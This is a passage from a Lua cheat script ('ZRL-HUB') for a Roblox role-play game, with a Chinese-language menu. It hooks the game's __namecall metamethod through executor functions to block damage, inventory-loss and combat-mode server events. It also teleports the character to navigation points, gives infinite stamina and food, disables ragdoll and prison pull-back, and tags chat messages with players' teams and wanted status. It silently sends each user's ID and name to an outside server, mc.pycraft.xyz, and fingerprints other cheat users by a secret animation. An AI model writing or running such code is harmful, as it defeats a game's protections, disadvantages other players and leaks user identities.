local function UnregisterDrawing(name)
    if CleanupRegistry.drawings[name] then
        pcall(function() CleanupRegistry.drawings[name]:Remove() end)
        CleanupRegistry.drawings[name] = nil
    end
end

local SharedDrawings = {
    fovCircle = nil,
    crosshair = nil,
    tracerLine = nil,
}

local function GetSharedFOVCircle()
    if not SharedDrawings.fovCircle then
        SharedDrawings.fovCircle = Drawing.new("Circle")
        SharedDrawings.fovCircle.Visible = false
        SharedDrawings.fovCircle.Thickness = 2
        SharedDrawings.fovCircle.Filled = false
        SharedDrawings.fovCircle.NumSides = 64
    end
    return SharedDrawings.fovCircle
end

local function GetSharedTracerLine()
    if not SharedDrawings.tracerLine then
        SharedDrawings.tracerLine = Drawing.new("Line")
        SharedDrawings.tracerLine.Visible = false
        SharedDrawings.tracerLine.Thickness = 2
        SharedDrawings.tracerLine.Transparency = 0.5
    end
    return SharedDrawings.tracerLine
end

local function CleanupAll()
    for name, conn in pairs(CleanupRegistry.connections) do
        pcall(function() conn:Disconnect() end)
    end
    CleanupRegistry.connections = {}
    for name, inst in pairs(CleanupRegistry.instances) do
        pcall(function() inst:Destroy() end)
    end
    CleanupRegistry.instances = {}
    for name, drawing in pairs(CleanupRegistry.drawings) do
        pcall(function() drawing:Remove() end)
    end
    CleanupRegistry.drawings = {}
    StopMainLoop()
end

local function StartMainLoop()
    if MainLoopConnection then return end
    MainLoopConnection = game:GetService("RunService").Heartbeat:Connect(function(dt)
        for _, task in ipairs(MainLoopTasks) do
            pcall(task.func, dt)
        end
    end)
end

local function StopMainLoop()
    if MainLoopConnection then
        MainLoopConnection:Disconnect()
        MainLoopConnection = nil
    end
end

StartMainLoop()

local ManagedCoroutines = {}

local function SpawnManaged(name, func)
    local co = coroutine.create(function()
        pcall(func)
    end)
    ManagedCoroutines[name] = co
    coroutine.resume(co)
    return co
end

local function StopManaged(name)
    if ManagedCoroutines[name] then
        coroutine.close(ManagedCoroutines[name])
        ManagedCoroutines[name] = nil
    end
end


local Players             = game:GetService("Players")
local UserInputService    = game:GetService("UserInputService")
local VirtualInputManager = game:GetService("VirtualInputManager")
local LocalPlayer         = Players.LocalPlayer
local HttpService         = game:GetService("HttpService")
local mainWindow              = nil
local isWindowOpen            = false
local selectedColor           = nil
local isRainbow               = false
local rainbowConnection       = nil
local borderRainbowConnection = nil
local isBorderRainbow         = true
local BORDER_SPEED            = 1.5
local borderEnabled           = false
local SETTINGS_FILE = "PYHub_Settings.txt"

local function loadSettings()
    local default = { randomBg = true, borderColor = nil, isBorderRainbow = true, borderEnabled = false }
    local success, data = pcall(function()
        return readfile(SETTINGS_FILE)
    end)
    if success and data then
        local decoded = HttpService:JSONDecode(data)
        return decoded
    end
    return default
end

local function saveSettings(settings)
    local data = HttpService:JSONEncode(settings)
    pcall(function()
        writefile(SETTINGS_FILE, data)
    end)
end

local settings = loadSettings()
isBorderRainbow = settings.isBorderRainbow or true
borderEnabled = settings.borderEnabled or false
local backgroundImages = {
    {url = ZRL.bgUrl, weight = 1},
}

local function getRandomBackground()
    return ZRL.bg or ZRL.bgUrl
end

local function applyBorderColor(color, isRainbowMode)
    local mainFrame = mainWindow and mainWindow.UIElements and mainWindow.UIElements.Main
    if not mainFrame then return end
    local stroke = mainFrame:FindFirstChild("MainBorder")
    if not stroke then return end
    local gradient = stroke:FindFirstChild("BorderGradient")
    if not gradient then return end
    stroke.Enabled = borderEnabled
    if isRainbowMode then
        if borderRainbowConnection then
            borderRainbowConnection:Disconnect()
            borderRainbowConnection = nil
        end
        gradient.Color = ColorSequence.new({
            ColorSequenceKeypoint.new(0, Color3.fromHex("FF0000")),
            ColorSequenceKeypoint.new(0.16, Color3.fromHex("FFA500")),
            ColorSequenceKeypoint.new(0.33, Color3.fromHex("FFFF00")),
            ColorSequenceKeypoint.new(0.5, Color3.fromHex("00FF00")),
            ColorSequenceKeypoint.new(0.66, Color3.fromHex("0000FF")),
            ColorSequenceKeypoint.new(0.83, Color3.fromHex("4B0082")),
            ColorSequenceKeypoint.new(1, Color3.fromHex("EE82EE"))
        })
        borderRainbowConnection = game:GetService("RunService").Heartbeat:Connect(function()
            if gradient and gradient.Parent then
                gradient.Rotation = (gradient.Rotation + BORDER_SPEED) % 360
            end
        end)

        settings.isBorderRainbow = true
        settings.borderColor = nil
    elseif color then
        if borderRainbowConnection then
            borderRainbowConnection:Disconnect()
            borderRainbowConnection = nil
        end
        stroke.Color = color
        gradient.Color = ColorSequence.new(color)
        gradient.Rotation = 0
        settings.isBorderRainbow = false
        settings.borderColor = color
    else
        if borderRainbowConnection then
            borderRainbowConnection:Disconnect()
            borderRainbowConnection = nil
        end
        stroke.Color = Color3.new(1, 1, 1)
        gradient.Color = ColorSequence.new(Color3.new(1, 1, 1))
        gradient.Rotation = 0
        settings.isBorderRainbow = false
        settings.borderColor = nil
    end
    settings.borderEnabled = borderEnabled
    saveSettings(settings)
end

function createMainWindow() if mainWindow then return mainWindow end
    mainWindow = Window
    isWindowOpen = true

do
local tab_T0 = safe("tab",function() return Window:AddTab{"主页","grid"} end)
local sec_T0 = tab_T0 and safe("sec",function() return tab_T0:AddSection("主页") end)
local MainTab = sec_T0 or ({})
safe("w",function() return sec_T0:AddParagraph{"ZRL-HUB","圣奥里脚本"} end)
safe("w",function() return sec_T0:AddParagraph{"玩家","当前服务器ID: " .. game.PlaceId} end)
local run = function(func) func() end

run(function()
    _G.CashConfig = {
        dataFetched = {
            cash = false
        }
    }
end)

run(function()
    _G.CashServices = {
        Players = game:GetService("Players"),
        LocalPlayer = game:GetService("Players").LocalPlayer
    }
end)

run(function()
    _G.CashLabels = {
        safe("w",function() return sec_T0:AddParagraph{"您的金钱:","暂无数据"} end)
    }
end)

run(function()
    local Players = _G.CashServices.Players
    local LocalPlayer = _G.CashServices.LocalPlayer
    local labels = _G.CashLabels
    local dataFetched = _G.CashConfig.dataFetched

    local lastCash = nil

    local function getCashText()
        local ok, text = pcall(function()
            local money = LocalPlayer.PlayerGui.GlobalGui.Left.Top.Stats.Money
            if not money then return nil end
            return money.Cash.Text
        end)
        if ok and text and text ~= "" then
            return text
        end
        return nil
    end

    local function updateCash()
        local cashText = getCashText()
        if cashText and cashText ~= lastCash and labels.cash then
            labels.cash:SetDesc(cashText)
            lastCash = cashText
            dataFetched.cash = true
            return true
        end
        return false
    end

    _G.CashUpdater = {
        update = function()
            updateCash()
        end,

        allDataFetched = function()
            for _, fetched in pairs(dataFetched) do
                if not fetched then
                    return false
                end
            end
            return true
        end
    }

    spawn(function()
        while true do
            task.wait(1)
            updateCash()
        end
    end)
end)

run(function()
    _G.CashUpdater.update()
end)

run(function()
    local LocalPlayer = _G.CashServices.LocalPlayer
    LocalPlayer.CharacterAdded:Connect(function()
        task.wait(0.5)
        _G.CashUpdater.update()
    end)
end)

run(function()
    spawn(function()
        while not _G.CashUpdater.allDataFetched() do
            task.wait(15)
            _G.CashUpdater.update()
        end
    end)
end)

do
    local _licLabel = nil
    pcall(function()
        safe("w",function() return sec_T0:AddParagraph{"授权信息","读取中..."} end)
    end)

    if _licLabel then
        local function _setL(txt)
            if _licLabel.SetDesc then
                pcall(function() _licLabel:SetDesc(txt) end)
            elseif _licLabel.Desc then
                pcall(function() _licLabel.Desc = txt end)
            end
        end

        local exeCount = 0
        local countFile = "sjxjksndhuzknehejmshzh.txt"
        pcall(function()
            if isfile and isfile(countFile) then
                local data = readfile(countFile)
                if data then
                    exeCount = tonumber(data) or 0
                end
            end
            exeCount = exeCount + 1
            if writefile then
                writefile(countFile, tostring(exeCount))
            end
        end)
        la_executions = exeCount

        pcall(function()
            local parts = {}
            if la_script_name then parts[#parts + 1] = tostring(la_script_name) end
            if la_is_premium then
                parts[#parts + 1] = "付费授权"
            else
                parts[#parts + 1] = "广告/免费"
            end
            if la_seconds_left then
                parts[#parts + 1] = "剩余 " .. tostring(math.floor(la_seconds_left / 60)) .. " 分钟"
            end

            if la_executions then
                parts[#parts + 1] = "执行 " .. tostring(la_executions) .. " 次"
            end

            if la_discord_name and la_discord_name ~= "N/A" then
                parts[#parts + 1] = "Discord: " .. tostring(la_discord_name)
            end
            if not la_exists then
                parts[#parts + 1] = "(本地运行)"
            end
            _setL(table.concat(parts, " · "))
        end)
    end
end

do
    local _statLabel = nil
    pcall(function()
        safe("w",function() return sec_T0:AddParagraph{"脚本用户统计","统计中..."} end)
    end)

    local _setDesc = nil
    if _statLabel then
        if _statLabel.SetDesc then
            _setDesc = function(txt) _statLabel:SetDesc(txt) end
        elseif _statLabel.SetTitle then
            _setDesc = function(txt) _statLabel:SetTitle(txt) end
        elseif _statLabel.Update then
            _setDesc = function(txt) _statLabel:Update({ Desc = txt }) end
        else
            _setDesc = function(txt) _statLabel.Desc = txt end
        end
    end

    local _lastTxt = nil
    local _shown = false

    local function _showStat(o, t, s)
        local txt = string.format("在线 %d 人 · 累计 %d 人 · 本服 %d 人", tonumber(o) or 0, tonumber(t) or 0, tonumber(s) or 0)
        if _shown and txt == _lastTxt then return end
        if _setDesc then
            local ok = pcall(_setDesc, txt)
            if ok then
                _lastTxt = txt
                _shown = true
            else
                _shown = false
            end
        end
    end

    task.spawn(function()
        local HS = game:GetService("HttpService")
        local Players = game:GetService("Players")
        local LocalPlayer = Players.LocalPlayer

        if not LocalPlayer then
            LocalPlayer = Players:WaitForChild("LocalPlayer", 10)
        end
        if not LocalPlayer then return end

        task.wait(0.5)

        local URL = "https://mc.pycraft.xyz/toolcount"
        local uid = tostring(LocalPlayer.UserId)
        local uname = HS:UrlEncode(LocalPlayer.Name)

        local req = request or http_request or (syn and syn.request) or (http and http.request)

        local function get(u)
            if req then
                local ok, res = pcall(req, { Url = u, Method = "GET" })
                if ok and res then
                    local b = res.Body or res.body
                    if type(b) == "string" and b ~= "" then
                        return b
                    end
                end
            end
            local ok2, b = pcall(function() return game:HttpGet(u) end)
            if ok2 and type(b) == "string" and b ~= "" then
                return b
            end
            return nil
        end

        local function decode(body)
            local ok, data = pcall(function() return HS:JSONDecode(body) end)
            if ok and type(data) == "table" then return data end
            return nil
        end

        local function pick(data, ...)
            local keys = { ... }
            for _, k in ipairs(keys) do
                if data[k] ~= nil then return data[k] end
            end
            for _, k in ipairs(keys) do
                local lk = string.lower(k)
                for dk, dv in pairs(data) do
                    if string.lower(dk) == lk then return dv end
                end
            end
            return nil
        end

        local function sendHeartbeat()
            task.spawn(function()
                pcall(get, URL .. "/heartbeat?uid=" .. uid .. "&name=" .. uname)
            end)
        end

        local ANIMATION_ID = "rbxassetid://507770239"

        local function getPlrPos(p)
            if not p then
                return nil
            end
            local ch = p.Character
            if ch then
                local part = ch:FindFirstChild("HumanoidRootPart")
                    or ch:FindFirstChild("UpperTorso")
                    or ch:FindFirstChild("Torso")
                    or ch:FindFirstChild("Head")
                if part and part.Position.Magnitude > 1 then
                    return part.Position
                end
            end
            local ap = p:GetAttribute("CharacterPosition") or p:GetAttribute("DelayedCharacterPosition")
            if ap and typeof(ap) == "Vector3" then
                return ap
            end
            return nil
        end

        local function isPlayingSecretAnimation(character)
            if not character or not character.Parent then return false end
            local humanoid = character:FindFirstChildOfClass("Humanoid")
            local animator = humanoid and humanoid:FindFirstChildOfClass("Animator")
            if not animator then return false end
            local ok, tracks = pcall(function()
                return animator:GetPlayingAnimationTracks()
            end)
            if not ok or not tracks then return false end
            for _, track in ipairs(tracks) do
                local anim = track.Animation
                if anim and anim.AnimationId == ANIMATION_ID then
                    local speed = track.Speed
                    if speed > 0.0117 and speed < 0.0119 then
                        return true
                    end
                end
            end
            return false
        end

        local function scanAndCache()
            if not genv.PiScriptUsers then genv.PiScriptUsers = {} end
            for _, player in ipairs(Players:GetPlayers()) do
                if player ~= LocalPlayer then
                    local character = player.Character
                    if character and character.Parent then
                        local humanoid = character:FindFirstChildOfClass("Humanoid")
                        local animator = humanoid and humanoid:FindFirstChildOfClass("Animator")
                        if animator and isPlayingSecretAnimation(character) then
                            if not table.find(genv.PiScriptUsers, player.UserId) then
                                table.insert(genv.PiScriptUsers, player.UserId)
                            end
                        end
                    end
                end
            end
        end

        local function cleanLeftUsers()
            if not genv.PiScriptUsers then genv.PiScriptUsers = {} end
            local stillInGame = {}
            for _, p in ipairs(Players:GetPlayers()) do
                stillInGame[p.UserId] = true
            end
            for i = #genv.PiScriptUsers, 1, -1 do
                if not stillInGame[genv.PiScriptUsers[i]] then
                    table.remove(genv.PiScriptUsers, i)
                end
            end
        end

        local function countCachedUsers()
            cleanLeftUsers()
            return #(genv.PiScriptUsers or {})
        end

        Players.PlayerRemoving:Connect(function(player)
            if genv.PiScriptUsers then
                local idx = table.find(genv.PiScriptUsers, player.UserId)
                if idx then
                    table.remove(genv.PiScriptUsers, idx)
                end
            end
        end)

        sendHeartbeat()

        local INTERVAL = 3
        local hbAccum = INTERVAL * 3
        local failCount = 0

        while true do
            local body = get(URL .. "/count")
            local data = body and decode(body)

            if data then
                failCount = 0
                local online = pick(data, "online", "Online", "onlineCount", "online_count", "onlines")
                local total  = pick(data, "total", "Total", "totalCount", "total_count", "totals", "all")

                scanAndCache()
                local userCount = countCachedUsers()

                _showStat(online, total, userCount)
            else
                failCount = failCount + 1
            end

            if hbAccum >= INTERVAL * 3 then
                sendHeartbeat()
                hbAccum = 0
            end
            hbAccum = hbAccum + INTERVAL

            local waitTime = INTERVAL
            if failCount > 0 then
                waitTime = math.min(INTERVAL * failCount, 9)
            end
            task.wait(waitTime)
        end
    end)
end

end
do
    local tab_T2 = safe("tab",function() return Window:AddTab{"主要","grid"} end)
    local sec_T2 = tab_T2 and safe("sec",function() return tab_T2:AddSection("主要") end)
    local MT = sec_T2 or ({})
local cm, chm
local lp         = game:GetService("Players").LocalPlayer
local RunService = game:GetService("RunService")
pcall(function()
    local fw = lp:WaitForChild("PlayerScripts", 15):WaitForChild("Framework", 15)
    if fw then
        pcall(function()
            cm = require(fw:WaitForChild("Core", 15))
        end)
        pcall(function()
            chm = require(fw:WaitForChild("Character", 15))
        end)
    end
end)

local staminaEnabled    = false
local foodEnabled       = false
local staminaConnection = nil
local foodConnection    = nil

local function startStaminaLoop()
    if staminaConnection then
        staminaConnection:Disconnect()
        staminaConnection = nil
    end

    if not staminaEnabled then return end
    staminaConnection = RunService.Heartbeat:Connect(function()
        if cm then
            pcall(function()
                cm.stamina = 100
            end)
        end
    end)
end

local function stopStaminaLoop()
    if staminaConnection then
        staminaConnection:Disconnect()
        staminaConnection = nil
    end
end

local function startFoodLoop()
    if foodConnection then
        foodConnection:Disconnect()
        foodConnection = nil
    end

    if not foodEnabled then return end
    foodConnection = RunService.Heartbeat:Connect(function()
        if cm then
            pcall(function()
                cm.food = 100
            end)
        end
    end)
end

local function stopFoodLoop()
    if foodConnection then
        foodConnection:Disconnect()
        foodConnection = nil
    end
end

safe("w",function() return sec_T2:AddToggle{"无限体力",false,function(Value)
        staminaEnabled = Value
        if Value then
            startStaminaLoop()
        else
            stopStaminaLoop()
        end
    end} end)
safe("w",function() return sec_T2:AddToggle{"无限饥饿",false,function(Value)
        foodEnabled = Value
        if Value then
            startFoodLoop()
        else
            stopFoodLoop()
        end
    end} end)
lp.CharacterAdded:Connect(function()
    task.wait(1)
    if staminaEnabled then
        startStaminaLoop()
    end
    if foodEnabled then
        startFoodLoop()
    end
end)
task.spawn(function()
    local oldNamecall = nil

    local function enableBlock()
        pcall(function()
            oldNamecall = hookmetamethod(game, "__namecall", function(self, ...)
                local args   = {...}
                local method = getnamecallmethod()
                if method == "FireServer" and args[1] == "combatMode" then
                    return nil
                end
                return oldNamecall(self, ...)
            end)
        end)
    end

    local function disableBlock()
        if oldNamecall then
            pcall(function()
                hookmetamethod(game, "__namecall", oldNamecall)
                oldNamecall = nil
            end)
        end
    end

    safe("w",function() return sec_T2:AddToggle{"战斗拦截",false,function(state)
            if state then
                enableBlock()
            else
                disableBlock()
            end
            WindUI:Notify({
                Title = "ZRL-HUB",
                Content = state and "已开启阻止战斗模式" or "已关闭阻止战斗模式",
                Duration = 2
            })
        end} end)
end)

MT:AddSeparator()
run = function(func) func() end
run(function()
    local Ragdoll = require(game.ReplicatedStorage.Modules.Ragdoll)
    local noRagdollEnabled = false
    local originalActivate       = Ragdoll.activate
    local originalActivateServer = Ragdoll.activateServer
    Ragdoll.activate = function(character, enable, duration, ...)
        if noRagdollEnabled and enable then
            return
        end
        return originalActivate(character, enable, duration, ...)
    end

    if Ragdoll.activateServer then
        Ragdoll.activateServer = function(character, enable, duration, ...)
            if noRagdollEnabled and enable then
                return
            end
            return originalActivateServer(character, enable, duration, ...)
        end
    end

    safe("w",function() return sec_T2:AddToggle{"防布娃娃",false,function(state)
            noRagdollEnabled = state
        end} end)
end)

local run = function(func) func() end

run(function()
    local ReplicatedStorage = game:GetService("ReplicatedStorage")
    local Players = game:GetService("Players")
    local RunService = game:GetService("RunService")
    local Workspace = game:GetService("Workspace")
    local LocalPlayer = Players.LocalPlayer

    local remote = ReplicatedStorage:FindFirstChild("Remote")
    local PlayerFunc = remote and remote:FindFirstChild("PlayerFunc")
    if not PlayerFunc then return end

    local enabled = false

    local flightConfig = {
        active = false,
        speed = 110000,
        maxStepSize = 100,
        hrp = nil,
        connection = nil,
    }

    local function stopFly()
        flightConfig.active = false
        if flightConfig.connection then
            flightConfig.connection:Disconnect()
            flightConfig.connection = nil
        end
        local char = LocalPlayer.Character
        local hum = char and char:FindFirstChildOfClass("Humanoid")
        if hum then
            pcall(function()
                hum:ChangeState(Enum.HumanoidStateType.Running)
                hum.PlatformStand = false
            end)
        end
    end

    local function startFlyTo(targetPos)
        if flightConfig.active then
            stopFly()
        end

        local char = LocalPlayer.Character
        if not char then return end
        local hrp = char:FindFirstChild("HumanoidRootPart")
        local hum = char:FindFirstChildOfClass("Humanoid")
        if not hrp or not hum then return end

        flightConfig.hrp = hrp
        flightConfig.active = true
        hum.PlatformStand = true

        flightConfig.connection = RunService.Heartbeat:Connect(function()
            if not flightConfig.active then return end
            if not hrp or not hrp.Parent then
                stopFly()
                return
            end

            local currentPos = hrp.Position
            local remaining = targetPos - currentPos
            local distance = remaining.Magnitude

            if distance < 2 then
                hrp.CFrame = CFrame.new(targetPos) * hrp.CFrame.Rotation
                hrp.Velocity = Vector3.zero
                stopFly()
                return
            end

            local moveDir = remaining.Unit
            local stepLen = math.min(flightConfig.speed * (1 / 60), distance)

            local steps = math.max(1, math.ceil(stepLen / flightConfig.maxStepSize))
            local stepVec = (moveDir * stepLen) / steps

            for i = 1, steps do
                if not flightConfig.active then break end
                currentPos = currentPos + stepVec
                hrp.CFrame = CFrame.new(currentPos) * hrp.CFrame.Rotation
                hrp.Velocity = Vector3.zero
            end
        end)
    end

    local oldInvoke
    oldInvoke = hookmetamethod(game, "__namecall", newcclosure(function(self, ...)
        local method = getnamecallmethod()
        if enabled and self == PlayerFunc and method == "InvokeServer" then
            local args = {...}
            if args[1] == "getNavigationPoint" then
                local result = oldInvoke(self, ...)

                if typeof(result) == "Vector3" then
                    task.spawn(function()
                        startFlyTo(result + Vector3.new(0, 3, 0))
                    end)
                end

                return result
            end
        end
        return oldInvoke(self, ...)
    end))

    safe("w",function() return sec_T2:AddToggle{"导航点传送",false,function(state)
            enabled = state
        end} end)
end)

local ReplicatedStorage = game:GetService("ReplicatedStorage")
local remote = ReplicatedStorage:WaitForChild("Remote"):WaitForChild("PlayerEvent")

local enabled = false

local mt = getrawmetatable(game)
local oldNamecall = mt.__namecall

setreadonly(mt, false)

mt.__namecall = newcclosure(function(self, ...)
    local method = getnamecallmethod()
    if enabled and self == remote and method == "FireServer" then
        local args = {...}
        if args[1] == "modifyInventory" then
            return
        end
    end
    return oldNamecall(self, ...)
end)

setreadonly(mt, true)

safe("w",function() return sec_T2:AddToggle{"防物品减少",false,function(state)
        enabled = state
    end} end)

run = function(func) func() end
run(function()
    local noDamageEnabled = false
    local mt              = getrawmetatable(game)
    local oldNamecall     = mt.__namecall
    setreadonly(mt, false)
    mt.__namecall = newcclosure(function(self, ...)
        local method = getnamecallmethod()
        local args   = {...}
        if noDamageEnabled and method == "FireServer" and tostring(self) == "PlayerEvent" then
            if args[1] == "takeDamage" then
                return
            end
        end

        return oldNamecall(self, ...)
    end)

    setreadonly(mt, true)
    safe("w",function() return sec_T2:AddToggle{"防摔伤",false,function(state)
            noDamageEnabled = state
        end} end)
end)
run = function(func) func() end
run(function()
    local pivotEnabled   = false
    local oldCharPivotTo = nil
    local oldNotify      = nil

    local function togglePivot(state)
        if state then
            if not oldCharPivotTo then
                local Algorithms = require(game.ReplicatedStorage.Modules.Algorithms)
                oldCharPivotTo = Algorithms.charPivotTo
                Algorithms.charPivotTo = function(...)
                    return nil
                end
            end
        else
            if oldCharPivotTo then
                local Algorithms = require(game.ReplicatedStorage.Modules.Algorithms)
                Algorithms.charPivotTo = oldCharPivotTo
                oldCharPivotTo = nil
            end
        end
    end

    local function toggleNotifyHook(state)
        local Core = require(game.Players.LocalPlayer.PlayerScripts.Framework.Core)
        if state then
            if not oldNotify then
                oldNotify = Core.notify
                Core.notify = function(config)
                    if config and config.message and string.find(config.message, "You can't leave prison yet") then
                        return nil
                    end
                    return oldNotify(config)
                end
            end
        else
            if oldNotify then
                Core.notify = oldNotify
                oldNotify = nil
            end
        end
    end

    safe("w",function() return sec_T2:AddToggle{"防越狱拉回",false,function(state)
            pivotEnabled = state
            togglePivot(state)
            toggleNotifyHook(state)
        end} end)
end)
local run = function(func) func() end

run(function()
    local Players = game:GetService("Players")
    local TextChatService = game:GetService("TextChatService")
    local StarterGui = game:GetService("StarterGui")

    local teamChineseNames = {
        Chef = "厨师",
        Civilian = "平民",
        Delivery = "配送员",
        Farmer = "农民",
        Fire = "消防员",
        Police = "警察",
        Medical = "医护人员",
        Prisoner = "囚犯",
        ["Road Service"] = "道路服务",
        Transit = "交通"
    }

    local teamColors = {
        Chef = Color3.fromRGB(255, 200, 0),
        Civilian = Color3.fromRGB(100, 200, 255),
        Delivery = Color3.fromRGB(255, 150, 50),
        Farmer = Color3.fromRGB(50, 200, 50),
        Fire = Color3.fromRGB(255, 50, 50),
        Police = Color3.fromRGB(50, 100, 255),
        Medical = Color3.fromRGB(255, 50, 255),
        Prisoner = Color3.fromRGB(255, 150, 150),
        ["Road Service"] = Color3.fromRGB(255, 255, 100),
        Transit = Color3.fromRGB(100, 255, 255)
    }

    local FUGITIVE_COLOR = Color3.fromRGB(255, 90, 60)

    local function isFugitive(player)
        if not player then return false end
        local wantedLevel = player:GetAttribute("WantedLevel")
        if wantedLevel and wantedLevel > 0 then return true end
        if player:GetAttribute("Pursuit") then return true end
        return false
    end

    local function enableTeamChat()
        pcall(function()
            StarterGui:SetCoreGuiEnabled(Enum.CoreGuiType.Chat, true)
        end)

        local chatWindow = TextChatService:FindFirstChildOfClass("ChatWindowConfiguration")
        local chatInput = TextChatService:FindFirstChildOfClass("ChatInputBarConfiguration")

        if chatWindow then chatWindow.Enabled = true end
        if chatInput then chatInput.Enabled = true end

        TextChatService.OnIncomingMessage = function(message)
            local properties = Instance.new("TextChatMessageProperties")
            if message.TextSource then
                local sender = Players:GetPlayerByUserId(message.TextSource.UserId)
                if sender then
                    local prefix

                    if isFugitive(sender) then
                        local c = FUGITIVE_COLOR
                        prefix = string.format(
                            "<font color=\"rgb(%d, %d, %d)\"><b>[逃犯]</b></font> ",
                            math.floor(c.R * 255), math.floor(c.G * 255), math.floor(c.B * 255)
                        )
                    elseif sender.Team then
                        local teamName = sender.Team.Name
                        local c = teamColors[teamName] or sender.TeamColor.Color
                        local cn = teamChineseNames[teamName] or teamName
                        prefix = string.format(
                            "<font color=\"rgb(%d, %d, %d)\"><b>[%s]</b></font> ",
                            math.floor(c.R * 255), math.floor(c.G * 255), math.floor(c.B * 255),
                            cn
                        )
                    else
                        prefix = "<font color=\"rgb(180, 180, 180)\">[无队伍]</font> "
                    end
                    properties.PrefixText = prefix .. (message.PrefixText or "")
                end
            end
            return properties
        end
    end

    local function disableTeamChat()

        TextChatService.OnIncomingMessage = function() end
    end

    safe("w",function() return sec_T2:AddToggle{"显示聊天框",false,function(Value)
            if Value then
                enableTeamChat()
            else
                disableTeamChat()
            end
        end} end)
end)
local Players     = game:GetService("Players")
local RS          = game:GetService("ReplicatedStorage")
local RunService  = game:GetService("RunService")
local LocalPlayer = Players.LocalPlayer

local Config = { VaultNotifier = false }

local NotificationLibrary = {}

local NotificationManager = {
    ActiveNotifications = {},
    Spacing = 10,
    StartYPosition = 20,
    CleanupTimer = nil
}

function NotificationManager:StartCleanupTimer()
    if self.CleanupTimer then return end
    self.CleanupTimer = RunService.Heartbeat:Connect(function()
        for i = #self.ActiveNotifications, 1, -1 do
            local notif = self.ActiveNotifications[i]
            if not notif or not notif.Gui or not notif.Gui.Parent then
                table.remove(self.ActiveNotifications, i)
            end
        end
    end)
end

function NotificationManager:CreateNotification(params)
    params = params or {}
    local title       = params.Title or "通知"
    local text        = params.Text or ""
    local duration    = params.Duration or 5
    local icon        = params.Icon or nil
    local strokeColor = params.StrokeColor or Color3.fromRGB(0, 200, 255)

    self:StartCleanupTimer()
    duration = math.max(1, tonumber(duration) or 5)

    local notification = Instance.new("ScreenGui")
    notification.Name = "Notification_" .. tick()
    notification.Parent = game:GetService("CoreGui")
    notification.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
    notification.ResetOnSpawn = false

    local notificationHeight = 80
    local newYPosition = self.StartYPosition + (notificationHeight + self.Spacing) * #self.ActiveNotifications

    local frame = Instance.new("Frame")
    frame.Name = "NotificationFrame"
    frame.Size = UDim2.new(0, 250, 0, notificationHeight)
    frame.Position = UDim2.new(1, 300, 0, newYPosition)
    frame.AnchorPoint = Vector2.new(0, 0)
    frame.BackgroundColor3 = Color3.fromRGB(30, 30, 30)
    frame.BackgroundTransparency = 0.2
    frame.BorderSizePixel = 0
    frame.Parent = notification
    frame.ZIndex = 10

    local stroke = Instance.new("UIStroke")
    stroke.Name = "Stroke"
    stroke.Thickness = 2
    stroke.Color = strokeColor
    stroke.Transparency = 0.2
    stroke.Parent = frame

    local corner = Instance.new("UICorner")
    corner.CornerRadius = UDim.new(0, 10)
    corner.Parent = frame

    local titleContainer = Instance.new("Frame")
    titleContainer.Name = "TitleContainer"
    titleContainer.Size = UDim2.new(0.85, 0, 0, 25)
    titleContainer.Position = UDim2.new(0.05, 0, 0.1, 0)
    titleContainer.BackgroundTransparency = 1
    titleContainer.Parent = frame
    titleContainer.ZIndex = 11

    if icon then
        local iconImage = Instance.new("ImageLabel")
        iconImage.Name = "Icon"
        iconImage.Size = UDim2.new(0, 20, 0, 20)
        iconImage.Position = UDim2.new(0, 0, 0.5, 0)
        iconImage.AnchorPoint = Vector2.new(0, 0.5)
        iconImage.BackgroundTransparency = 1
        iconImage.Image = icon
        iconImage.Parent = titleContainer
        iconImage.ZIndex = 12
    end

    local titleLabel = Instance.new("TextLabel")
    titleLabel.Name = "TitleLabel"
    titleLabel.Size = UDim2.new(1, icon and -25 or 0, 1, 0)
    titleLabel.Position = UDim2.new(0, icon and 25 or 0, 0, 0)
    titleLabel.BackgroundTransparency = 1
    titleLabel.Text = "<font color='#00FFFF'>" .. title .. "</font>"
    titleLabel.RichText = true
    titleLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
    titleLabel.TextSize = 16
    titleLabel.Font = Enum.Font.GothamBold
    titleLabel.TextXAlignment = Enum.TextXAlignment.Left
    titleLabel.Parent = titleContainer
    titleLabel.ZIndex = 12

    local messageLabel = Instance.new("TextLabel")
    messageLabel.Name = "MessageLabel"
    messageLabel.Size = UDim2.new(0.85, 0, 0, 35)
    messageLabel.Position = UDim2.new(0.05, 0, 0.45, 0)
    messageLabel.BackgroundTransparency = 1
    messageLabel.Text = text
    messageLabel.RichText = true
    messageLabel.TextColor3 = Color3.fromRGB(220, 220, 220)
    messageLabel.TextSize = 14
    messageLabel.Font = Enum.Font.Gotham
    messageLabel.TextXAlignment = Enum.TextXAlignment.Left
    messageLabel.TextYAlignment = Enum.TextYAlignment.Top
    messageLabel.TextWrapped = true
    messageLabel.Parent = frame
    messageLabel.ZIndex = 11

    local closeButton = Instance.new("TextButton")
    closeButton.Name = "CloseButton"
    closeButton.Size = UDim2.new(0, 18, 0, 18)
    closeButton.Position = UDim2.new(0.9, 0, 0.1, 0)
    closeButton.BackgroundTransparency = 1
    closeButton.Text = "×"
    closeButton.TextColor3 = Color3.fromRGB(255, 255, 255)
    closeButton.TextSize = 18
    closeButton.Font = Enum.Font.GothamBold
    closeButton.Parent = frame
    closeButton.ZIndex = 11

    closeButton.MouseButton1Click:Connect(function()
        self:RemoveNotification(notification, true)
    end)

    frame.BackgroundTransparency = 1
    for _, child in pairs(frame:GetDescendants()) do
        if child:IsA("TextLabel") or child:IsA("ImageLabel") or child:IsA("TextButton") then
            child.Visible = false
        end
    end

    local notificationData = {
        Gui = notification,
        Frame = frame,
        Height = notificationHeight,
        Index = #self.ActiveNotifications + 1,
        CloseButton = closeButton,
        Duration = duration,
        CreatedAt = tick()
    }
    table.insert(self.ActiveNotifications, notificationData)

    frame:TweenPosition(UDim2.new(1, -270, 0, newYPosition),
        Enum.EasingDirection.Out, Enum.EasingStyle.Quad, 0.4, true)

    task.delay(0.2, function()
        if not frame or not frame.Parent then return end
        frame.BackgroundTransparency = 0.2
        for _, child in pairs(frame:GetDescendants()) do
            if child:IsA("TextLabel") or child:IsA("ImageLabel") or child:IsA("TextButton") then
                child.Visible = true
            end
        end
    end)

    notificationData.TimerActive = true
    coroutine.resume(coroutine.create(function()
        task.wait(duration)
        if notificationData.TimerActive and notification and notification.Parent then
            self:RemoveNotification(notification, false)
        end
    end))

    return notification
end

function NotificationManager:RemoveNotification(notificationToRemove, userClosed)
    local foundIndex = nil
